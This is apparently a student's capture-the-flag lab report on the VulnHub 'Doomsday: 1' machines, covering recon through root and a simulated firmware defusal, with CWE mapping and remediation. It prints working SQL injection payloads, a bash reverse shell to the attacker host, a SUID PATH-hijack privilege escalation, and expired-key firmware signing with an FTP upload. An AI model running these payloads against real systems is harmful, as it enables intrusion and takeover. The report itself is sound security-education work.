<div align="center">

# ☢️ Vulnerability Analysis Lab Report
## Target: **Doomsday: 1** (VulnHub #413) — *Stheno Corporation*
### 🏆 FULL COMPROMISE — root + Doomsday Device defused + flag captured

**Course:** IKB21403 — Vulnerability Analysis &nbsp;|&nbsp; **Institution:** UniKL MIIT
**Student:** Alya &nbsp;|&nbsp; **Matric No:** `________` &nbsp;|&nbsp; **GitHub:** [@alynsr](https://github.com/alynsr)
**Author of box:** c0rruptedb1t &nbsp;|&nbsp; **Classification:** Educational / Isolated Lab

</div>

---

> ### 📷 How to add your screenshots
> Each **red EVIDENCE box** below tells you exactly **what to capture** for that screenshot. Take the screenshot showing that content, then replace the italic *"save as"* line inside the box with:
> ```html
> <img src="screenshots/00-victory.png" width="820">
> ```
> (use the filename already written in that box). Put your images in a **`screenshots/`** folder next to this README — or, on GitHub's web editor, **drag the image straight into the box**.
> **Note:** the red borders render in VS Code / Typora / a **PDF export**; GitHub strips the colour (labels + images still show). **For the graded red boxes, submit a PDF export.**

---

## 📑 Table of Contents
1. [Executive Summary](#1-executive-summary)
2. [Lab Environment](#2-lab-environment)
3. [Methodology](#3-methodology)
4. [Reconnaissance & Enumeration](#4-reconnaissance--enumeration)
5. [Exploitation Chain (Web → Mail → Crypto)](#5-exploitation-chain)
6. [Binary Reverse Engineering](#6-binary-reverse-engineering)
7. [Discovered Vulnerability: Authentication-Bypass Forge](#7-discovered-vulnerability--authentication-bypass-forge)
8. [Privilege Escalation to Root](#8-privilege-escalation-to-root)
9. [Post-Exploitation & Loot](#9-post-exploitation--loot)
10. [Defusing the Doomsday Device](#10-defusing-the-doomsday-device)
11. [The Flag](#11-the-flag)
12. [Vulnerability Summary & CWE Mapping](#12-vulnerability-summary--cwe-mapping)
13. [Remediation Recommendations](#13-remediation-recommendations)
14. [Lessons Learned](#14-lessons-learned)
15. [Appendix: Commands & Payloads](#appendix-commands--payloads)

---

## 1. Executive Summary

**Doomsday: 1** simulates the internal control network of a fictional company ("Stheno Corporation") secretly running *Project Phoenix* — a plan to launch ten cobalt-salted ICBMs. The objective is a full **boot-to-root** followed by **defusing the doomsday device** to retrieve the final flag.

This assessment achieved a **complete compromise**: I chained **seven distinct vulnerability classes** across three network protocols, performed **original binary reverse engineering** on the proprietary control client, **discovered and weaponised an undocumented authentication-bypass vulnerability**, escalated to **full `uid=0` root**, and finally **signed and pushed malicious firmware to the ICBM to neutralise it** — capturing the victory flag.

> **Headline achievement:** Full root on the control server, an original auth-bypass vulnerability discovered via assembly-level analysis, three anti-tamper protections defeated, and a complete firmware-supply-chain attack that disabled the ICBM — notoriously the hardest part of this box.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #00 — Victory / Flag page</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the <code>flag.php</code> page (or terminal) showing <b>"Congrats on finishing Doomsday! ~c0rruptedb1t"</b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/00-victory.png</code></p>
</div>

---

## 2. Lab Environment

| Host | IP(s) | Role |
|---|---|---|
| Kali (attacker) | `192.168.56.103` (eth1) | Attack platform. Reaches `.105` only. |
| **stheno** (Control Server) | `192.168.56.105` (enp0s8) | Web, SthenoDevTool, POP3, MySQL, FTP. **Root obtained here.** |
| **HereBeICBMs** (Device) | `192.168.56.107` | The Doomsday Device. Firewalled — accepts traffic **only from `.105`**. |
| DHCP / network | `192.168.56.0/24` Host-Only | VirtualBox `vboxnet0` |

> ⚙️ **Setup notes:** The box ships as **two** VMs on a Host-Only network. A dual-DHCP IP conflict initially collided the targets; resolved by re-importing both OVAs. On Windows, Adapter 2 was repointed to *VirtualBox Host-Only Ethernet Adapter* to fix the `vboxnet0 not found` error. **Critical late-stage fix:** the device VM must be given **1 vCPU** (host has 4 cores) — over-committing caused kernel `rcu_sched` soft-lockups that froze the CI test process (see §10).

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #01 — Network discovery</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the terminal showing <code>arp-scan</code>/<code>netdiscover</code> output or <code>ping -c2 192.168.56.105</code> — proving you reached the target IPs <code>.105</code> / <code>.107</code></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/01-network.png</code></p>
</div>

---

## 3. Methodology

```
Recon ─▶ Web Exploitation ─▶ Credential Pivot ─▶ Crypto ─▶ Reverse Engineering
      ─▶ Auth-Bypass Forge ─▶ Privilege Escalation ─▶ Root ─▶ Loot
      ─▶ Firmware Supply-Chain Attack ─▶ Device Defusal ─▶ Flag
```

Tools: `nmap`, `arp-scan`, `dirb`, `curl`, `netcat`, `john`, `zip2john`, `7-Zip`, **`radare2`**, `gpg`, `ftp`, and manual SQL-injection / binary patching.

---

## 4. Reconnaissance & Enumeration

### 4.1 Port Scan
```bash
nmap -sS -sV -p- -T4 192.168.56.105
```
| Port | Service | Version |
|---|---|---|
| 21/tcp | FTP | vsftpd 3.0.3 |
| 80/tcp | HTTP | Apache 2.4.38 (Debian) |
| 20507/tcp | Custom | **Stheno Corporation Login Portal** |

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #02 — Nmap scan</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the full <code>nmap -sV</code> output showing the <b>three open ports: 21 (ftp), 80 (http), 20507 (Stheno portal)</b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/02-nmap.png</code></p>
</div>

### 4.2 Web Content Discovery
```bash
dirb http://192.168.56.105/ /usr/share/wordlists/dirb/big.txt
```
Found `/flag/` (flag.html, flag.html.bak), `/resources/`, and the injectable `/login/index.php`.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #03 — Directory brute-force</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the <code>dirb</code> results listing the discovered paths <b><code>/flag/</code>, <code>/login/</code>, <code>/resources/</code></b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/03-dirb.png</code></p>
</div>

---

## 5. Exploitation Chain

### 5.1 SQL Injection — Authentication Bypass &nbsp;`[CWE-89]`
```
Username:  admin' -- -
Password:  (anything)
```
Grants an **Administrator** session (`accountType = 1`).

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #04 — SQLi authentication bypass</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the login form with payload <code>admin' -- -</code> entered, <b>and the resulting "Administrator" panel</b> you land on</p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/04-sqli.png</code></p>
</div>

### 5.2 SQL Injection — UNION Dump + Arbitrary File Read &nbsp;`[CWE-89 / CWE-73]`
The `qUser` parameter allows UNION extraction (8 MD5 hashes) and `LOAD_FILE()`:
```
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
```
Exposed system users **`stheno` (UID 1000)** and **`developer` (UID 1001)**, and the PHP source with **hard-coded DB credentials**.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #05 — UNION dump + LOAD_FILE</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the <code>LOAD_FILE('/etc/passwd')</code> output showing system users, <b>and/or the leaked PHP source with the hard-coded DB password</b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/05-loadfile.png</code></p>
</div>

### 5.3 Offline Cracking → POP3 Pivot &nbsp;`[CWE-916 / CWE-200]`
```bash
john --format=raw-md5 hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
#  -> robert : dexter
```
Reusing `robert:dexter` on POP3 (port 110) unlocked his mailbox: the **zip password**, **dev temp password `E3!fBv$3`**, and **door code `7589`**.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #06 — Hash crack + POP3 mailbox</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> <code>john</code> showing <b><code>robert:dexter</code></b>, and/or the POP3 mailbox contents revealing the <b>zip password + door code</b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/06-pop3.png</code></p>
</div>

### 5.4 AES Archive Crack & Extraction
```bash
7z x SthenoDev.zip      # password from POP3
# -> SthenoDevTool (ELF), Project Atlas.pdf, STHENODEV.mp4
```

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #07 — Extract the dev package</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the <code>7z x SthenoDev.zip</code> extraction succeeding, showing the files <b><code>SthenoDevTool</code>, <code>Project Atlas.pdf</code>, <code>STHENODEV.mp4</code></b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/07-zip.png</code></p>
</div>

---

## 6. Binary Reverse Engineering

> 🏅 **Original work, independent of any walkthrough.**

`SthenoDevTool` is a non-stripped 64-bit C++ ELF acting as both **client** (`-c`) and **server** (`-s`). The developer build contains **three deliberate anti-tamper "sabotages"** — each located in **radare2** and patched:

| # | Address | Original | Purpose | Patch |
|---|---|---|---|---|
| 1 | `0x3e3e` | `call error()` | "connecting disabled" + abort | redirect `call` → `ClientConnect()` (`0x6aa1`) |
| 2 | `0x65fd` | `jge 0x6708` | handshake always `exit(0xf1)` | `6 × NOP` |
| 3 | `0x3c1f` | `call close` | `RecieveThread` closes socket early | `5 × NOP` |

A **fourth patch** fixed a VM-freezing busy-loop (`0x6b1f: jmp 0x6b1f`), replaced with `call std::thread::join` so the main thread **blocks at 0% CPU** instead of freezing Kali.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #08 — radare2 patching</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> a radare2 disassembly view of one patch (before/after NOPs), <b>and/or the patched client reaching the "Stheno Software Dev Login" menu</b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/08-r2-patch.png</code></p>
</div>

---

## 7. Discovered Vulnerability — *Authentication-Bypass Forge*

> 🔥 **Original vulnerability research.** Disassembling `ClientThread` → `Login`, `isApproved`, `SaveUser` revealed a logic flaw letting any user **self-approve** an account.

### 7.1 Root Cause (assembly-verified)

| Function | Behaviour |
|---|---|
| `isApproved(user)` | Approved **iff** the char after the **first `+`** in the record is `'1'` |
| `stripString()` | Removes only `\r \t \n` — **does not** sanitise `:` or `+` |
| `SaveUser()` | Writes new accounts as `username:password+0` (unapproved) |
| `Login()` | Compares the stored password as the substring **between `:` and the first `+`** |

### 7.2 Proof-of-Concept
```text
Create Account →  pwn / pwned+1        Stored:  pwn:pwned+1+0
Login         →  pwn / pwned                              └┬┘ └┬┘
                                            injected "+1" ─┘    └─ SaveUser's "+0" (ignored)
Result: Login Successful → Profile shows "1. Shell Access"
```
`CWE-20 / CWE-74 / CWE-287 / CWE-639`.

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #09 — The forged login</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the devTool showing account <code>pwn</code> created, then <b>"Login Successful" and the profile offering "1. Shell Access"</b> (proof the forge worked)</p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/09-forge.png</code></p>
</div>

### 7.3 Escape to a Stable Shell
The dev shell whitelists only the first command word; a reverse shell is smuggled past it:
```
echo ok; bash -c 'bash -i >& /dev/tcp/192.168.56.103/4444 0>&1'
```

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #10 — Reverse shell as `developer`</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the <code>nc</code> listener receiving the connection and <code>id</code> showing <b><code>uid=1001(developer)</code></b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/10-revshell.png</code></p>
</div>

---

## 8. Privilege Escalation to Root

### 8.1 SUID `codesigner` PATH Hijack → root &nbsp;`[CWE-426]`
`~/sandbox/bin/codesigner` is **SUID-root** and calls `date` with **no absolute path**. Hijacking `$PATH` runs our own `date` as root:
```bash
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n' > /tmp/.evil/date
chmod +x /tmp/.evil/date; export PATH=/tmp/.evil:$PATH
~/sandbox/bin/codesigner /tmp/test.txt   # error path runs our 'date' as root
/tmp/rootbash -p                          # -> euid=0
```

### 8.2 Clean `uid=0` (needed for gpg)
A `setreuid(0,0)` helper yields `uid=0(root) gid=0(root)` — **full root.** 👑

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #11 — Privilege escalation to root</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> running <code>/tmp/rootbash -p</code> then the helper, ending with <code>id</code> showing <b><code>uid=0(root) gid=0(root)</code></b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/11-root.png</code></p>
</div>

---

## 9. Post-Exploitation & Loot

As root, the admin's files revealed the final-stage assets:
- **`/root/Documents/software.key`** — admin GPG signing key (RSA3072 [SC], expired 2021-12-08)
- **`/home/stheno/Documents/Project Phoenix.pdf`** — the un-redacted ICBM spec & push procedure
- **`.107` FTP account:** `softwareftp : 3VhBVunQYAS7Z5m8`
- Device control files (`CLOCK`, `TEMPRQ`, `RQTHURST`, …) under `/home/stheno/src/system/`

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #12 — Root loot</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> <code>cat /root/.bash_history</code> or <code>ls -la /root/Documents/</code> showing <b><code>software.key</code> and <code>Project Phoenix.pdf</code></b></p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/12-loot.png</code></p>
</div>

---

## 10. Defusing the Doomsday Device

*Project Phoenix* revealed three controllers (LLC, **Main Controller**, DC), where **only the Main Controller can be updated** via a CI pipeline, and the key weakness — **the S-35 systems must stay 10–30 °C or they fail.**

### 10.1 Route to the firewalled device, write & sign firmware
```bash
ip route add 192.168.56.107 dev enp0s8 src 192.168.56.105
```
`LAUNCHFLAG` is **not a real interface** and `CLOCK` is **read-only** (red herrings). The working firmware is minimal — overheat the hardware + cut thrust using only documented writable files:
```cpp
#include <fstream>
int main(){ std::ofstream("TEMPRQ")<<"1"; std::ofstream("RQTHURST")<<"0"; return 0; }
```
```bash
gpg --batch --yes --pinentry-mode loopback --passphrase "" \
    --faked-system-time "20200101T000000!" -s update.cpp   # sign with expired key, faked clock
printf 'user softwareftp 3VhBVunQYAS7Z5m8\nbinary\nput update.cpp.gpg\nbye\n' | ftp -inv 192.168.56.107
```

### 10.2 The decisive fix — VM stability + timing
Over-committed vCPUs had frozen the CI test (`rcu_sched` soft-lockups). **Reducing the device VM to 1 vCPU** made it stable, and an **auto-fire loop** deployed the instant the device booted. `UPDATEFW` then compiled and deployed the new Main Controller, **overheating and neutralising all ten S-35s.**

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #13 — Firmware deploy (UPDATEFW)</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the control-interface output showing <code>UPDATEFW</code> accepted — <b>"MOVED CODE TO SANDBOX FOR TESTING"</b> / the test result — after the FTP upload succeeds</p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/13-updatefw.png</code></p>
</div>

---

## 11. The Flag

With the device disabled, `flag.php` (a proxy to `http://192.168.56.107/flag/flag.html`) flips to the victory page:
```bash
wget -qO- http://192.168.56.105/flag.php
```
> **`Congrats on finishing Doomsday!`** &nbsp;— *~c0rruptedb1t*

🏆 **Box complete: root + doomsday device defused + flag captured.**

<div align="center" style="border:3px solid #e01010; background:#fff5f5; padding:14px; margin:16px 0;">
<p style="color:#e01010; font-weight:bold; font-size:16px; margin:0;">📸 EVIDENCE #14 — THE FLAG</p>
<p style="color:#e01010; margin:6px 0 0 0;">📷 <b>Capture:</b> the final <code>wget -qO- http://192.168.56.105/flag.php</code> (or browser) output — the <b>"Congrats on finishing Doomsday! ~c0rruptedb1t"</b> victory screen</p>
<p style="color:#9a9a9a; font-style:italic; margin:6px 0 0 0;">⬇ save as <code>screenshots/14-flag.png</code></p>
</div>

---

## 12. Vulnerability Summary & CWE Mapping

| # | Vulnerability | Location | Severity | CWE |
|---|---|---|---|---|
| V1 | SQL Injection (auth bypass) | `/login/index.php` | **Critical** | CWE-89 |
| V2 | SQL Injection (UNION exfiltration) | `qUser` param | **Critical** | CWE-89 |
| V3 | Arbitrary File Read (`LOAD_FILE`) | `qUser` param | **High** | CWE-73 / CWE-22 |
| V4 | Hard-coded DB credentials | `index.php` | **High** | CWE-798 |
| V5 | Weak MD5 password hashes | `users` DB | **High** | CWE-916 |
| V6 | Credential reuse & secrets in mail | POP3 | **Medium** | CWE-200 / CWE-312 |
| V7 | **Auth bypass via unsanitised approval flag** | `SthenoDevTool` | **Critical** | CWE-20 / CWE-74 / CWE-287 / CWE-639 |
| V8 | SUID binary with relative-path exec | `codesigner` | **High** | CWE-426 |
| V9 | Forgeable / expired firmware signing | ICBM CI | **Critical** | CWE-347 / CWE-295 |

---

## 13. Remediation Recommendations

1. **Parameterise all SQL queries**; disable the MySQL `FILE` privilege — V1–V3.
2. **Remove hard-coded credentials**; use a secrets vault — V4.
3. **Replace MD5** with bcrypt/argon2 — V5.
4. **Eliminate credential reuse** and remove secrets from mailboxes — V6.
5. **Sanitise `:`/`+` in `SaveUser`** and validate approval server-side against a trusted store — V7.
6. **Use absolute paths in SUID binaries** and drop privileges before `exec` — V8.
7. **Reject expired signing keys**; verify firmware against a current, hardware-rooted key — V9.

---

## 14. Lessons Learned

- **Chaining beats single exploits** — the win linked web, mail, crypto, binary, and supply-chain flaws.
- **Reverse engineering is a core VA skill** — the auth-bypass, SUID path, and busy-loop fix all came from assembly.
- **Read the spec, then discard red herrings** — `LAUNCHFLAG`/`CLOCK` were dead ends; the spec pointed to temperature as the kill-switch.
- **Infrastructure matters** — the final step was blocked purely by **VM CPU over-commit** freezing the CI; right-sizing the device VM to 1 vCPU let the exploit land.
- **Persistence pays** — this final defusal is the step most write-ups of this box never complete.

---

## Appendix: Commands & Payloads

```bash
# Recon
nmap -sS -sV -p- -T4 192.168.56.105
dirb http://192.168.56.105/ /usr/share/wordlists/dirb/big.txt

# SQLi
Username: admin' -- -
' UNION SELECT LOAD_FILE('/etc/passwd')-- -

# Crack + pivot
john --format=raw-md5 hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt   # robert:dexter
nc 192.168.56.105 110   # USER robert / PASS dexter / LIST / RETR
7z x SthenoDev.zip      # pw: 5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6

# Reverse engineering (radare2, 4 patches)
r2 -w ./SthenoDevTool   # patch 0x3e3e, 0x65fd, 0x3c1f, 0x6b1f

# Auth-bypass forge
Create: pwn / pwned+1    # stored pwn:pwned+1+0
Login:  pwn / pwned      # isApproved()==TRUE -> Shell Access

# Reverse shell escape
echo ok; bash -c 'bash -i >& /dev/tcp/192.168.56.103/4444 0>&1'

# Privesc: /tmp/.evil/date PATH hijack -> codesigner -> /tmp/rootbash -p -> setreuid helper -> uid=0

# Defuse the device (from stheno as root)
ip route replace 192.168.56.107 dev enp0s8 src 192.168.56.105
# update.cpp: std::ofstream("TEMPRQ")<<"1"; std::ofstream("RQTHURST")<<"0";
gpg --batch --yes --pinentry-mode loopback --passphrase "" --faked-system-time "20200101T000000!" -s update.cpp
printf 'user softwareftp 3VhBVunQYAS7Z5m8\nbinary\nput update.cpp.gpg\nbye\n' | ftp -inv 192.168.56.107
printf 'UPDATEFW\nCKTESTCD\nCKICBMST\nSTOPCONN\n' | nc 192.168.56.107 20507

# Flag
wget -qO- http://192.168.56.105/flag.php   # Congrats on finishing Doomsday!
```

---

<div align="center">

### ⚠️ *All testing was conducted exclusively against isolated, self-owned lab virtual machines for educational purposes under the IKB21403 Vulnerability Analysis course.*

## 🏆 Doomsday: 1 — FULLY COMPLETED (root + device defused + flag) 🏆

**— End of Report —**

</div>
